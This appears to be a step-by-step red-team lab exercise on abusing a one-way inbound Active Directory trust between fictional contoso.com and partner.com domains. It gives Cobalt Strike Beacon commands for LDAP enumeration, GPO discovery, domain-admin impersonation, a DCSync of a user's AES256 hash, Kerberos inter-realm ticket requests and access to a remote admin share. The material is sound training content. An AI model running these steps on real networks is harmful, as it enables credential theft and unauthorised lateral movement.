!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective for this lab is to gain access to a foreign domain across a one-way inbound trust.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

<br />

> [!NOTE]
> @lab.Activity(beacon)

===

## Enumeration

Enumerate information about the trust.

1. [ ] Launch Cobalt Strike and connect to the team server.
1. [ ] Interact with the medium-integrity Beacon and enumerate the trust.

    ```Beacon-nocolor
    ldapsearch (objectClass=trustedDomain) --attributes trustDirection,trustPartner,trustAttributes,flatname
    ```

    > [+HELP] What do these results mean?
    >
    > - trustDirection 1 is TRUST_DIRECTION_INBOUND
    > - trustAttributes 8 is TRUST_ATTRIBUTE_FOREST_TRANSITIVE

1. [ ] Enumerate the Foreign Security Principals Container of the foreign domain.

    ```Beacon-nocolor
    ldapsearch (objectClass=foreignSecurityPrincipal) --attributes objectSid,memberOf --hostname partner.com --dn DC=partner,DC=com
    ```

    > [!HELP] This will show that the SID *S-1-5-21-3926355307-1661546229-813047887-6102*, which is an object current domain, is a member of a "Contoso Users" group in the foreign domain.

1. [ ] Identify what that local SID is.

    ```Beacon-nocolor
    ldapsearch (objectSid=S-1-5-21-3926355307-1661546229-813047887-6102) --attributes samAccountType,distinguishedName
    ```

	> [!HELP] This output shows that it's a domain group called "Partner Jump Users".

1. [ ] Enumerate members of that group.

	```Beacon-nocolor
    ldapsearch "(&(|(samAccountType=805306368)(samAccountType=268435456))(memberof=CN=Partner Jump Users,CN=Users,DC=contoso,DC=com))" --attributes distinguishedName
    ```

    > [!HELP] This will return any users or groups that are members of "Partner Jump Users".

1. [ ] Find a domain controller in the foreign domain.
    
    ```Beacon-nocolor
    nslookup _ldap._tcp.dc._msdcs.partner.com 10.10.120.1 SRV
    ```

===

## Discovery

Enumerate the foreign domain to find where members of the "Contoso Users" group may have privileged access.

1. [ ] List GPOs.

	```Beacon-nocolor
    ldapsearch (objectClass=groupPolicyContainer) --hostname par-dc-1.partner.com --dn DC=partner,DC=com --attributes displayName,gPCFileSysPath
    ```

	> [!HELP] This will reveal a GPO called "Contoso Jump Users"

1. [ ] Download the GPO's *GptTmpl.inf* file.

	```Beacon-nocolor
    download \\partner.com\SysVol\partner.com\Policies\{DFE606B4-CA59-4AD6-9BCE-55AF35888129}\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf
    ```

1. [ ] Sync it to your Attacker desktop and open it in Notepad.

	> [!HELP] It will show that the SID *S-1-5-21-4244029708-1901239654-2578485347-1104* is a member of *S-1-5-32-544*, which is the local administrators group.

1. [ ] You can confirm that this is the "Contoso Users" group and that it has the SID from CONTOSO, *S-1-5-21-3926355307-1661546229-813047887-6102*, is a member.

	```Beacon-nocolor
    ldapsearch (objectSid=S-1-5-21-4244029708-1901239654-2578485347-1104) --hostname par-dc-1.partner.com --dn DC=partner,DC=com --attributes samAccountType,samAccountName,member
    ```

1. [ ] Find where that GPO is linked.

	```Beacon-nocolor
    ldapsearch (&(|(objectClass=organizationalUnit)(objectClass=domain))(gPLink=*{DFE606B4-CA59-4AD6-9BCE-55AF35888129}*)) --hostname par-dc-1.partner.com --dn DC=partner,DC=com --attributes objectClass,name
    ```

	> [!HELP] This will reveal that GPO is linked to the entire top-level domain.

1. [ ] Find what computers exist in the foreign domain.

	```Beacon-nocolor
    ldapsearch (samAccountType=805306369) --hostname par-dc-1.partner.com --dn DC=partner,DC=com --attributes distinguishedName
    ```

===

## Exploitation

1. [ ] Use the high-integrity Beacon to impersonate the *dyork* user (who is a domain admin in the current domain).
2. [ ] DCSync *rsteel*'s AES256 hash.
    1. +++dcsync contoso.com CONTOSO\rsteel+++

1. [] Obtain a TGT for *rsteel*.

    ```Beacon-nocolor
    krb_asktgt /user:rsteel /aes256:05579261e29fb01f23b007a89596353e605ae307afcd1ad3234fa12f94ea6960
    ```

2. [ ] Use the TGT to request an inter-realm referral ticket.

	```Beacon-nocolor
    krb_asktgs /service:krbtgt/partner.com /ticket:[TGT]
    ```

1. [ ] Use the inter-realm ticket to request a service ticket for CIFS on *par-jmp-1*.

    ```Beacon-nocolor
    krb_asktgs /service:cifs/par-jmp-1.partner.com /targetdomain:partner.com /dc:par-dc-1.partner.com /ticket:[INTER-REALM]
    ```

1. [] Use the service ticket to access the service in the trusting domain.
  1. +++ls \\\\par-jmp-1.partner.com\\c$+++
  
<br />

> [!KNOWLEDGE] In this lab, you have taken advantage of legit access assigned across a one-way inbound trust.